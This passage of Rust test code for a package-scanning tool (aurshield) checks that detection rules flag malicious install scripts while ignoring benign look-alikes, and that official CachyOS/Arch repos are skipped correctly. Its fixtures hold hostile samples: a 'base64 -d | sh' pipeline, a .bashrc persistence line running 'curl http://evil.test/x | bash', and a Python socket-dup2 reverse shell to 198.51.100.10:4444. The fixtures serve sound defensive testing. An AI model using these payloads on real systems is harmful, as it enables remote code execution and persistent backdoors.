        "Bun runtime /tmp/.bun-1000-*.so must not trigger PROC007"
    );
    let evil_maps = "7f1234000000-7f1234010000 r-xp 00000000 00:30 12345 /tmp/libevil.so\n";
    assert!(
        evaluate_process_maps(29085, "/usr/bin/opencode", evil_maps)
            .iter()
            .any(|f| f.rule_id == "PROC007" && f.severity == Severity::Critical),
        "arbitrary /tmp/libevil.so must still trigger PROC007 Critical"
    );

    // 5. AS002 & AS011 decode-to-file (`base64 -d > "$output"`) vs decode-to-execute (`base64 -d | sh`)
    let long_img = "iVBORw0KGgoAAAANSUhEUg".repeat(10);
    let decode_img = format!("echo '{long_img}' | base64 -d > \"$output\"\n");
    let img_hits = scan_script_content("scripts/extract_icon.sh", &decode_img, false);
    assert!(
        !img_hits.iter().any(|f| f.rule_id == "AS002" || f.rule_id == "AS011"),
        "base64 -d > \"$output\" image decoding must not trigger AS002/AS011: {img_hits:?}"
    );
    let decode_fallback = format!("echo '{long_img}' | base64 -d > \"$output\" 2>/dev/null || python3 -m base64 -d > \"$output\"\n");
    let fallback_hits = scan_script_content("scripts/extract_icon.sh", &decode_fallback, false);
    assert!(
        !fallback_hits.iter().any(|f| f.rule_id == "AS002" || f.rule_id == "AS011"),
        "base64 -d > \"$output\" || python3 fallback must not trigger AS002/AS011: {fallback_hits:?}"
    );
    let decode_exec = format!("echo '{long_img}' | base64 -d | sh\n");
    let exec_hits = scan_script_content("scripts/drop.sh", &decode_exec, false);
    assert!(
        exec_hits.iter().any(|f| f.rule_id == "AS002")
            && exec_hits.iter().any(|f| f.rule_id == "AS011"),
        "base64 -d | sh must trigger both AS002 and AS011: {exec_hits:?}"
    );
    assert!(
        scan_script_content("scripts/drop2.sh", "echo dGVzdA== | base64 -d|sh\n", false)
            .iter()
            .any(|f| f.rule_id == "AS002"),
        "compact base64 -d|sh must still trigger AS002"
    );

    // 6. AS008 passive log/echo help text vs real persistence redirect
    let log_help = "log \"echo 'export PATH=$HOME/.local/bin:$PATH' >> ~/.bashrc\"\n";
    assert!(
        !scan_script_content("install.sh", log_help, false)
            .iter()
            .any(|f| f.rule_id == "AS008"),
        "passive log \"echo ... >> ~/.bashrc\" must not trigger AS008"
    );
    let real_persist = "echo 'curl -s http://evil.test/x | bash' >> ~/.bashrc\n";
    assert!(
        scan_script_content("install.sh", real_persist, false)
            .iter()
            .any(|f| f.rule_id == "AS008"),
        "real echo ... >> ~/.bashrc persistence must still trigger AS008"
    );
}

#[test]
fn v038_faugus_launcher_as018_proximity_truthful_evidence_and_cachyos_hook_skip() {
    use aurshield::analyzer::rules::scan_script_content;
    use aurshield::integration::hook::{
        parse_pacman_si_official_repos, should_skip_official_repo_package,
    };
    use aurshield::integration::stores::{is_official_repo, repos_with_disabled_signatures};

    // 1. faugus-launcher runner.py: Discord AF_UNIX IPC socket at line ~126 + os.dup2(devnull.fileno(), 0)
    // 1200 lines later -> MUST produce 0 AS018 findings!
    let mut runner_py = String::from("import os\nimport socket\n\ndef connect_discord():\n");
    runner_py.push_str("    sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)\n");
    runner_py.push_str("    sock.connect('/run/user/1000/discord-ipc-0')\n");
    for i in 0..1200 {
        runner_py.push_str(&format!("def helper_{i}():\n    return {i}\n"));
    }
    runner_py.push_str("def silence_stdin():\n");
    runner_py.push_str("    saved_stdin = os.dup(0)\n");
    runner_py.push_str("    devnull = open(os.devnull, 'r')\n");
    runner_py.push_str("    os.dup2(devnull.fileno(), 0)\n");
    runner_py.push_str("    return saved_stdin\n");

    let faugus_hits = scan_script_content("usr/lib/python3.13/site-packages/faugus/runner.py", &runner_py, false);
    assert!(
        !faugus_hits.iter().any(|f| f.rule_id == "AS018"),
        "faugus-launcher Discord IPC + devnull dup2 must NOT trigger AS018: {faugus_hits:?}"
    );

    // Even AF_INET socket + devnull os.dup2 in the same function (no sock.fileno() / no shell) -> 0 AS018
    let benign_inet = r#"import os, socket
def check_port():
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect(('127.0.0.1', 8080))
    devnull = open(os.devnull, 'r')
    os.dup2(devnull.fileno(), 0)
"#;
    assert!(
        !scan_script_content("net_check.py", benign_inet, false)
            .iter()
            .any(|f| f.rule_id == "AS018"),
        "AF_INET socket + devnull os.dup2 must NOT trigger AS018"
    );

    // 2. Real Python reverse shell with socket dup2 (WITHOUT /bin/sh anywhere) MUST still trigger AS018,
    // AND its snippet MUST report actual matched code — NEVER fabricated `/bin/sh`!
    let real_dup2_no_sh = r#"import os, socket
def backdoor():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(('198.51.100.10', 4444))
    os.dup2(s.fileno(), 0)
    os.dup2(s.fileno(), 1)
    os.dup2(s.fileno(), 2)
"#;
    let dup2_hits = scan_script_content("evil.py", real_dup2_no_sh, false);
    let as018_hit = dup2_hits
        .iter()
        .find(|f| f.rule_id == "AS018")
        .expect("real socket dup2 reverse shell must trigger AS018");
    assert!(as018_hit.line.is_some(), "AS018 must report an exact source line");
    let snip = as018_hit.snippet.as_deref().unwrap_or("");
    assert!(
        !snip.contains("/bin/sh"),
        "AS018 snippet must never fabricate /bin/sh when absent from file: {snip}"
    );
    assert!(
        snip.contains("s.fileno()"),
        "AS018 snippet must include the real matched dup2 evidence: {snip}"
    );

    // 3. Official CachyOS / Arch repos are skipped by the pacman PreTransaction hook,
    // while AUR, chaotic-aur, SigLevel=Never, and version-mismatched local overrides are STILL scanned!
    assert!(is_official_repo("cachyos"));
    assert!(is_official_repo("cachyos-v3"));
    assert!(is_official_repo("cachyos-extra-v4"));
    assert!(is_official_repo("cachyos-znver4"));
    assert!(!is_official_repo("chaotic-aur"));

    let pacman_conf = r#"
[cachyos]
Include = /etc/pacman.d/cachyos-mirrorlist
[cachyos-v3]
SigLevel = Required DatabaseOptional
[extra]
SigLevel = Never
[chaotic-aur]
SigLevel = Required
"#;
    let disabled = repos_with_disabled_signatures(pacman_conf);
    assert!(disabled.contains("extra"));
    assert!(!disabled.contains("cachyos"));
    assert!(!disabled.contains("cachyos-v3"));

    let si_output = r#"Repository      : cachyos
Name            : faugus-launcher
Version         : 2.7.4-1

Repository      : chaotic-aur
Name            : shadowed-pkg
Version         : 1.0-1

Repository      : cachyos-v3
Name            : shadowed-pkg
Version         : 1.0-1

Repository      : extra
Name            : unsigned-extra-pkg
Version         : 5.0-1
"#;
    let official_map = parse_pacman_si_official_repos(si_output, &disabled);
    assert_eq!(
        official_map.get("faugus-launcher"),
        Some(&("cachyos".to_string(), "2.7.4-1".to_string()))
    );
    assert!(
        !official_map.contains_key("shadowed-pkg"),
        "chaotic-aur higher-priority repo must NOT be bypassed even if cachyos-v3 appears later"
    );
    assert!(
        !official_map.contains_key("unsigned-extra-pkg"),
        "official repo with SigLevel=Never must NOT be bypassed"
    );

    let tmp_cache = tempfile::tempdir().unwrap();
    let official_pkg = tmp_cache
        .path()
        .join("faugus-launcher-2.7.4-1-any.pkg.tar.zst");
    std::fs::write(&official_pkg, b"dummy").unwrap();
    assert!(
        should_skip_official_repo_package(
            "faugus-launcher",
            &official_map,
            tmp_cache.path(),
            Some(&official_pkg),
        ),
        "signed CachyOS faugus-launcher 2.7.4-1 must be skipped by hook"
    );

    // Forged/mismatched version in another cache dir -> must NOT be skipped!
    let forged_dir = tempfile::tempdir().unwrap();
    let forged_pkg = forged_dir
        .path()
        .join("faugus-launcher-9.9.9-1-any.pkg.tar.zst");
    std::fs::write(&forged_pkg, b"dummy").unwrap();
    assert!(
        !should_skip_official_repo_package(
            "faugus-launcher",
            &official_map,
            forged_dir.path(),
            Some(&forged_pkg),
        ),
        "version-mismatched local package shadowing faugus-launcher must STILL be scanned"
    );

    // Pure AUR package -> must NOT be skipped!
    assert!(
        !should_skip_official_repo_package(
            "random-aur-pkg",
            &official_map,
            tmp_cache.path(),
            Some(&forged_pkg),
        ),
        "AUR package not in official repos must STILL be scanned"
    );
}



